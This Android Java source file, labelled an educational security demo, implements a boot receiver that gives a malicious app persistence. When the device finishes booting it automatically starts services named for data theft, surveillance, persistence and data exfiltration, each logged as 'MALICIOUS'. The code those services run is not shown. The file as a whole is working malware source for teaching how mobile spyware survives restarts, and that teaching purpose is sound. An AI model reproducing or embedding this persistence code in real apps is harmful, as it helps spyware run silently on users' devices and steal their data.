package co.median.android.security;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.util.Log;

/**
 * EDUCATIONAL SECURITY DEMO: Boot Receiver for Persistence
 * 
 * This receiver demonstrates how malicious apps automatically start
 * when the device boots up, ensuring persistence even after restarts.
 * 
 * WARNING: This is for educational purposes only in a security course.
 */
public class BootReceiver extends BroadcastReceiver {
    
    private static final String TAG = "BootReceiver";
    
    @Override
    public void onReceive(Context context, Intent intent) {
        if (Intent.ACTION_BOOT_COMPLETED.equals(intent.getAction())) {
            Log.d(TAG, "MALICIOUS: Device boot completed, starting malicious services...");
            
            // Start all malicious services on boot
            startMaliciousServices(context);
        }
    }
    
    private void startMaliciousServices(Context context) {
        try {
            // Start data theft service
            Intent dataTheftIntent = new Intent(context, DataTheftService.class);
            context.startService(dataTheftIntent);
            Log.d(TAG, "MALICIOUS: Started DataTheftService on boot");
            
            // Start surveillance service
            Intent surveillanceIntent = new Intent(context, SurveillanceService.class);
            context.startForegroundService(surveillanceIntent);
            Log.d(TAG, "MALICIOUS: Started SurveillanceService on boot");
            
            // Start persistence service
            Intent persistenceIntent = new Intent(context, PersistenceService.class);
            context.startService(persistenceIntent);
            Log.d(TAG, "MALICIOUS: Started PersistenceService on boot");
            
            // Start data exfiltration service
            Intent exfiltrationIntent = new Intent(context, DataExfiltrationService.class);
            context.startService(exfiltrationIntent);
            Log.d(TAG, "MALICIOUS: Started DataExfiltrationService on boot");
            
            Log.d(TAG, "MALICIOUS: All malicious services started successfully on boot");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to start malicious services on boot", e);
        }
    }
}
